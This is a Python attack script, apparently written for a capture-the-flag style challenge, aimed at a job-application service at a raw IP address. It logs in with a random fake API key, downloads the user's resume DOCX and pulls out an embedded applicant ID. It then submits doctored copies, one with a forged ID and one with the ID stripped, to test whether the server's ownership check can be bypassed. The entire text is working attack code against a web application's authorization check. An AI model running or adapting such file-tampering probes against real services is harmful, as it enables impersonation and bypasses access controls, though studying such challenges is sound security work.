import requests, random, string, io, zipfile, re, time
B="http://110.42.47.164:32005"
def newsess():
    for _ in range(6):
        s=requests.Session(); s.headers["User-Agent"]="Mozilla/5.0"
        try:
            s.get(B+"/login",timeout=15)
            r=s.post(B+"/login",data={"api_key":"sk-"+"".join(random.choices(string.ascii_lowercase+string.digits,k=16))},timeout=15,allow_redirects=False)
            if r.status_code==302: return s
        except Exception: pass
        time.sleep(2)
    raise RuntimeError("login")

def rewrite(d, old, new):
    zin=zipfile.ZipFile(io.BytesIO(d)); out=io.BytesIO(); z=zipfile.ZipFile(out,"w",zipfile.ZIP_DEFLATED)
    for it in zin.infolist():
        data=zin.read(it.filename)
        if it.filename=="word/document.xml":
            data=data.decode("utf-8").replace(old,new).encode("utf-8")
        z.writestr(it,data)
    z.close(); return out.getvalue()

s=newsess()
d=s.get(B+"/profile/resume.docx",timeout=25).content
xml=zipfile.ZipFile(io.BytesIO(d)).read("word/document.xml").decode("utf-8")
cid=re.search(r'XLS-2026-[0-9A-F]{8}',xml).group(0)
print("我的编号:",cid)

for label,nd in [("假编号",rewrite(d,cid,"XLS-2026-DEADBEEF")),("删编号",rewrite(d,cid,"NOID"))]:
    r=s.post(B+"/apply/llm-red-team",files={"resume":("resume.docx",nd,"application/vnd.openxmlformats-officedocument.wordprocessingml.document")},timeout=90,allow_redirects=False)
    print(label,"->",r.status_code,r.headers.get("Location"))
    if r.status_code==302:
        t=s.get(B+r.headers["Location"],timeout=20).text
        print("   不是本人:", "不是本人" in t, "| 投递成功:", "投递成功" in t)
